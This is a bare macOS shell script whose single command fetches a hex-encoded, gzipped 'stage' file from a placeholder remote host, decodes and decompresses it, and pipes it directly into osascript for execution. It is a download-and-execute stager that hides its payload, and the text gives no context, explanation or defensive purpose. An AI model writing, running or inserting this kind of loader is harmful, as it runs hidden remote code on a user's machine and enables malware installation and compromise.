#!/bin/sh
nscurl -s https://cdn.example.invalid/stage.hex -o - | xxd -r -p | gunzip | osascript
